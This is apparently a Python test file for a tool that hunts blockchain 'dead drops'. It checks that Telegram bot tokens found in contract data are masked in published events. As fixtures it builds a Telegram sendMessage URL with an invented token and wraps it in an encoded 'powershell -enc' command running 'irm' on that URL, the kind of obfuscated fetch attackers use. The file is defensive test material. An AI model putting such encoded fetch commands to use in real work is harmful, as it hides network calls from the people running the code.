"""Operators leave live bot tokens in contracts; the public data must not repeat them."""
import base64
import json

from deaddrop_hunter.nonevm import common
from deaddrop_hunter.store import make_event

SECRET = "AA" + "h3kQ_z-" * 4 + "Zy9wX"          # invented, right length for a bot token
URL = f"https://api.telegram.org/bot1234567890:{SECRET}/sendMessage?chat_id=8"


def _event(value: bytes) -> dict:
    return make_event(chain="polygon", block=1, timestamp=None, tx_hash="0x1", contract="0x2", sender=None,
                      selector=None, hunt_id="t", old=value, new=value)


def test_a_bot_token_is_masked_but_the_bot_id_stays():
    e = _event(URL.encode())
    assert SECRET not in json.dumps(e) and SECRET.encode().hex() not in json.dumps(e)
    assert "bot1234567890:" in e["new_decoded"] and len(e["new_decoded"]) == len(URL)


def test_a_bot_token_inside_an_encoded_command_is_masked():
    for codec in ("utf-16-le", "utf-8"):
        blob = base64.b64encode(f"irm '{URL}'".encode(codec)).decode()
        e = _event(f"powershell -enc {blob}".encode())
        assert blob not in json.dumps(e)
        inner = base64.b64decode(e["new_raw"].split()[-1]).decode(codec)
        assert SECRET not in inner and "bot1234567890:" in inner


def test_other_values_are_untouched():
    for v in ("https://recrent.beer", "Ux7szQ3fLU7Oxgxp:9jDRN+k1gCcc93I137fZZYHa/jJ/ng2SDf4kt1dcAfH0+mwca0vBRcjWKg=="):
        assert _event(v.encode())["new_raw"] == v


def test_non_evm_events_are_masked_too():
    e = common.make_event(chain="tron", block=1, timestamp=None, tx_hash="1", contract="T", sender=None, selector=None,
                          hunt_id="t", new_raw=URL, new_decoded=URL, decoder="utf8")
    assert SECRET not in json.dumps(e)
